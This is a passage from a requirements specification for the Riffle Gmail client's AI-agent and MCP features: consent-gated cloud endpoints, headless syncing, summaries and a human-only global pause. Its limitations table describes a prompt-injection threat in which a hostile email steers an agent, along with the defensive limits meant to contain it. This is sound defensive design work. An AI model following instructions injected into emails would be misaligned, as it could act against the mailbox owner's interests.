- **REQ-AGT-30** A cloud endpoint, when configured, is used only for accounts the user ticks one by one (D27). For an account of data-owner class `client`, the endpoint can be ticked only if the account's consent record lists that endpoint among its allowed model endpoints (15 REQ-SEC-26). A confirmation dialog alone is not enough. The Agents view shows which provider processed each message.
  Acceptance: With a cloud key set and only the personal account ticked, a message arriving in the Deverge account produces no request to the cloud host (verified with a proxy log), and the personal account's message shows "processed by: <provider>". Ticking a `client` account for that endpoint is refused while its consent record does not list the endpoint, and succeeds once the record lists it.
- **REQ-AGT-31** The inbox agent processes at most one message at a time against a local endpoint by default, and stops sending new work while macOS Low Power Mode is on or the battery is below 20%. It processes the backlog in arrival order once conditions clear.
  Acceptance: With Low Power Mode enabled, 10 arriving messages are classified by stages 1–5 and 7–8 only and queued for the model. Disabling Low Power Mode drains the queue in arrival order, which the audit timestamps show.

### Headless operation

- **REQ-AGT-32** With every window closed, Riffle keeps syncing, running rules, serving MCP and running the inbox agent, and holds an App Nap activity assertion (`NSProcessInfo.beginActivity`, through `riffle-platform`) while that work is pending.
  Acceptance: With the window closed for 30 minutes and App Nap left enabled, a test message is classified and delivered to a subscribed MCP client within 90 s of reaching Gmail.
- **REQ-AGT-33** After sleep or a network loss, Riffle catches up with incremental sync and runs rules and agent delivery over the missed messages in arrival order before it marks the account "up to date".
  Acceptance: With 20 messages sent to the account while the Mac sleeps, after wake a subscribed client receives 20 `message_added` events in Gmail `internalDate` order, and the account status reaches "up to date" only after the 20th.

### Summaries

- **REQ-AGT-34** A summary set by the inbox agent or by an MCP client is stored locally against the thread with its author and time, is shown above the thread in the reader with a mark naming the author, and never replaces the message content.
  Acceptance: After `set_summary` from `bob`, opening the thread shows the summary with "Summary by bob · 10:42" above the first message, and the metadata panel command still shows the original headers and body.

### Global pause

- **REQ-AGT-35** Riffle has one global **Pause agents** state covering every MCP client and `inbox-agent`, switched only by a human from Settings (12 REQ-SET-11), the menu bar extra (14 REQ-PLT-09), the App and Dock menus (11) or the command `agents.toggle_pause` (any key binding is 09's). While paused (D80): every write tool returns `-32010` `agents_paused`, changes nothing and is audited with outcome `paused`; the inbox agent makes no model requests and no writes, while new messages are still classified by stages 1–5 and 7–8 and queued for it; reads, resources, subscriptions, `events_since` and `wait_for_mail` keep working, still subject to the 15 REQ-SEC-33 read limit (`-32012` `read_rate_limited`, REQ-AGT-17), and events keep accruing; `get_status` and `riffle://status` report `paused: true`; `agents_paused` and `agents_resumed` events are appended; and the state survives a restart. On resume the inbox agent drains its queue in arrival order. A client paused by its own write budget gets `rate_limited` (REQ-AGT-17), and the global pause takes precedence when both apply.
  Acceptance: With pause on, `mark_done([id])` from `bob` returns `-32010` with `data.reason = "agents_paused"`, the message keeps `INBOX` in Gmail (`messages.get`), and the audit shows outcome `paused`. In the same state `get_thread` from `bob` succeeds and `events_since` returns an `agents_paused` event, and a message arriving while paused gets a stage 1–5 or 7–8 class but no request reaches the model endpoint (proxy log). After quitting and relaunching Riffle, `get_status` still reports `paused: true`. After resume, the same `mark_done` call succeeds and removes `INBOX`, and the queued message is sent to the model.

## Limitations and how they are overcome

| Limitation | Effect | How Riffle overcomes it |
|---|---|---|
| Many agent hosts do not show MCP resource notifications to the model | A "react to new mail" loop may never be woken | `wait_for_mail` long-poll and the `triage-new-mail` prompt. The cursor log means a loop that starts late misses nothing |
| MCP 2026-07-28 removed stream resumability | A dropped subscription loses notifications | Notifications are only a hint. The event log with cursors is the record (REQ-AGT-11) |
| Not every client speaks 2026-07-28 yet | Older hosts would fail to connect | Dual-version serving (REQ-AGT-01) |
| Cloud-hosted agents (ChatGPT in OpenAI's cloud) cannot reach a local-only server | "Bob on ChatGPT" cannot work the app in v1 | Stated in Settings (REQ-AGT-04). Bob runs locally over stdio or the socket, or keeps using Gmail directly. A remote mode needs a new threat model in 15 first (D30) |
| Prompt injection cannot be fully prevented by fencing | A hostile email could steer an agent | Damage is bounded by design: no send path (REQ-AGT-10), labels only under `ai/`, no lowering of deterministic classes (REQ-AGT-26), drafts reviewed with remote content blocked (REQ-AGT-20), write budgets (REQ-AGT-17), the global pause (REQ-AGT-35) and bulk revert (REQ-AGT-16). Together these remove the "exfiltration" leg of the lethal trifecta |
| Small local models classify less reliably | Misclassification | Deterministic stages decide first, below-threshold output falls through to stages 7–8, and agents cannot bury a stage 1–5 class (REQ-AGT-26) |
| Nothing processes while the Mac is asleep or Riffle has quit | Mail is not triaged overnight | Catch-up on wake (REQ-AGT-33). Launching at login is in `14-platform-architecture.md`. An always-on server worker is listed as later work in VISION.md |
| Gmail per-user API quotas | A runaway agent could exhaust quota for the human too | Write budgets per client, the global pause, and grouping a client's changes into `users.messages.batchModify` calls |
| Summaries and the event log are local state | The Gmail iOS app does not show them | Allowed: neither is triage state. Every triage outcome (class, `ai/` labels, done, star) is a Gmail label |

## Cross-file dependencies

This revision needs these changes in files 08 does not own. Each is listed for the orchestrator, and none is made here.

| File | Change | Why |
|---|---|---|
| `15-security-privacy.md` | REQ-SEC-24: Pause refuses **writes** with `agents_paused` and stops the inbox agent; reads continue, subject to the REQ-SEC-33 read limit (REQ-AGT-35) | D80 |
| `15-security-privacy.md` | REQ-SEC-19: use 08's scope names (`write:labels`, `write:triage`, `write:drafts`, `write:summaries`) in place of `label`, `triage` and `draft` | One scope vocabulary |
| `15-security-privacy.md` | D5 says `HumanCaller`'s constructor is "private to `riffle-app`", but the type is used by `riffle-core`'s action API, and Rust cannot make a constructor in one crate private to another. 15 should state the actual mechanism (for example a sealed constructor in `riffle-core` that takes a proof value only `riffle-app` can build), keeping 14's rule that `riffle-core` does not depend on `riffle-send` (REQ-PLT-24) | D32 |
| `12-settings.md` | REQ-SET-11 Acceptance: use `mark_done` returning `agents_paused` (a `get_thread` call keeps working while paused) | D80 |
| `12-settings.md` | The Agents & MCP pane mirrors 08's values and names exactly: the batch cap of REQ-AGT-14 (1–100, default 50), the limits of REQ-AGT-17 (120 calls/min, 2,000 bodies/hr, 600 changes/hr), and 08's `read:*` / `write:*` scope names. REQ-SET-11 Pause refuses writes only; reads continue | D56, D80 |
| `05-compose.md` | Add **Reject** with an optional reason to Agent Drafts beside Approve, Edit and Discard. Say that `draft_reviewed` is emitted once, at send, Discard or Reject, and never at Approve. On send it reports `edited` if the body sent differs from the agent's last write, from any source (a queue edit with `I` or a compose edit), and `approved` otherwise, as REQ-CMP-53 already says | D57, D81, REQ-AGT-19 |
| `03-inbox-triage.md` | None required. 08 now adopts 03's `ai/class/*` input-label model (D82). Optionally list MCP `set_class` and the inbox agent as stage 6's only inputs | REQ-AGT-36 |
| `09-keyboard-commands.md` | List the command `agents.toggle_pause` (and give it a binding if 09 wants one) | D29: 09 owns bindings |
| `11-menus.md` | App menu and Dock menu item "Pause Agents" / "Resume Agents", bound to `agents.toggle_pause` | REQ-AGT-35 |

## References

- MCP 2026-07-28 changelog — https://modelcontextprotocol.io/specification/2026-07-28/changelog
- MCP subscriptions (`subscriptions/listen`) — https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/subscriptions
- MCP Streamable HTTP transport (Origin validation, localhost binding) — https://modelcontextprotocol.io/specification/2026-07-28/basic/transports/streamable-http
- MCP 2025-11-25 resources and `resources/subscribe` — https://modelcontextprotocol.io/specification/2025-11-25/server/resources
- MCP authorization (considered and not used for local clients) — https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization
- JSON-RPC 2.0 error codes (server-error range −32000 to −32099) — https://www.jsonrpc.org/specification#error_object
- Official Rust MCP SDK (`rmcp`) — https://github.com/modelcontextprotocol/rust-sdk
- Ollama OpenAI compatibility — https://docs.ollama.com/api/openai-compatibility
- LM Studio OpenAI-compatible endpoints — https://lmstudio.ai/docs/app/api/endpoints/openai
- llama.cpp `llama-server` — https://github.com/ggml-org/llama.cpp/tree/master/tools/server
- Simon Willison, "The lethal trifecta for AI agents" — https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- OWASP LLM01 Prompt Injection — https://genai.owasp.org/llmrisk/llm01-prompt-injection/
- HEY Screener (new-sender gating pattern) — https://www.hey.com/features/the-screener/
